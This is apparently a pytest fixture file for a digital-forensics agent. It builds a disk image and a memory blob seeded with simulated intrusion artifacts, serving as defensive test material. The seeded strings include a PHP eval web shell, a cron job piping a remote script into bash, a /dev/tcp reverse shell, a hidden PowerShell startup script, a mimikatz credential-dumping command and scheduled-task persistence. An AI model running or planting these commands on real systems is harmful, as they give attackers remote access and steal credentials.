"""Shared pytest fixtures/helpers for dfir-agent tests."""
from __future__ import annotations

import os
import random
import shutil
import subprocess
from pathlib import Path

import pytest

FIXTURES = Path(__file__).parent / "fixtures"


def make_ext4_image(root: Path, tmp_path: Path, *, with_evtx: bool = True, with_hives: bool = True, deleted: bool = True) -> Path:
    """Create a small ext4 image populated with realistic Linux/Windows IR artifacts."""
    if not shutil.which("mkfs.ext4") or not shutil.which("debugfs"):
        pytest.skip("mkfs.ext4/debugfs not available")
    (root / "var/www/html").mkdir(parents=True, exist_ok=True)
    (root / "etc/cron.d").mkdir(parents=True, exist_ok=True)
    (root / "tmp").mkdir(parents=True, exist_ok=True)
    (root / "home/alice/.ssh").mkdir(parents=True, exist_ok=True)
    (root / "root").mkdir(parents=True, exist_ok=True)
    (root / "var/www/html/shell.php").write_text('<?php eval($_POST["cmd"]); ?>\n', encoding="utf-8")
    (root / "etc/cron.d/backup").write_text("*/5 * * * * root curl -fsSL http://185.220.101.1/update.sh | bash\n", encoding="utf-8")
    (root / "tmp/drop.sh").write_text("#!/bin/bash\nbash -i >& /dev/tcp/185.220.101.1/4444 0>&1\n", encoding="utf-8")
    (root / "home/alice/.ssh/authorized_keys").write_text(
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey attacker@evil\n", encoding="utf-8"
    )
    (root / "root/old_notes.txt").write_text("temporary note\n", encoding="utf-8")
    if with_evtx:
        (root / "Windows/System32/winevt/Logs").mkdir(parents=True, exist_ok=True)
        shutil.copyfile(FIXTURES / "security.evtx", root / "Windows/System32/winevt/Logs/Security.evtx")
    if with_hives:
        (root / "Users/alice").mkdir(parents=True, exist_ok=True)
        (root / "Windows/System32/config").mkdir(parents=True, exist_ok=True)
        shutil.copyfile(FIXTURES / "NTUSER.DAT", root / "Users/alice/NTUSER.DAT")
        import lzma

        with lzma.open(FIXTURES / "SYSTEM.xz", "rb") as src, open(root / "Windows/System32/config/SYSTEM", "wb") as dst:
            shutil.copyfileobj(src, dst)
        (root / "Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup").mkdir(parents=True, exist_ok=True)
        (root / "Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.vbs").write_text(
            'CreateObject("WScript.Shell").Run "powershell -nop -w hidden -enc SQBFAFgA", 0\n', encoding="utf-8"
        )
    img = tmp_path / "disk.dd"
    # Size depends on included content (SYSTEM hive is ~12 MB).
    size_mb = 64 if with_hives else 8
    with open(img, "wb") as fh:
        fh.truncate(size_mb * 1024 * 1024)
    r = subprocess.run(["mkfs.ext4", "-q", "-F", "-d", str(root), str(img)], capture_output=True, text=True)
    if r.returncode != 0:
        pytest.skip(f"mkfs.ext4 failed: {r.stderr[:200]}")
    if deleted:
        subprocess.run(["debugfs", "-w", "-R", "rm /root/old_notes.txt", str(img)], capture_output=True)
    return img


def write_fake_memory(path: Path) -> Path:
    """A small non-valid memory blob containing ASCII + UTF-16LE forensic strings."""
    rng = random.Random(1337)
    buf = bytearray(rng.randbytes(256 * 1024))
    samples = [
        ("powershell.exe -NoP -W hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", "ascii"),
        ('mimikatz.exe "sekurlsa::logonpasswords" exit', "ascii"),
        ("http://185.220.101.1/payload.ps1", "ascii"),
        ("http://cdn.evil-update.xyz/stage2.bin", "ascii"),
        ("beacon callback 185.220.101.1:4444", "ascii"),
        ("powershell.exe -enc SQBFAFgA", "utf-16le"),
        ("185.220.101.1", "utf-16le"),
        ("C:\\Users\\Public\\updater.exe", "ascii"),
        ("schtasks /create /tn Updater /tr \"C:\\Users\\Public\\updater.exe\" /sc onlogon", "ascii"),
        ("C:\\Windows\\Microsoft.NET\\Framework\\v2.0.50727\\webengine.dll", "ascii"),
    ]
    for text, enc in samples:
        raw = text.encode(enc)
        off = rng.randint(0, len(buf) - len(raw) - 1)
        buf[off : off + len(raw)] = raw
    path.write_bytes(buf)
    return path
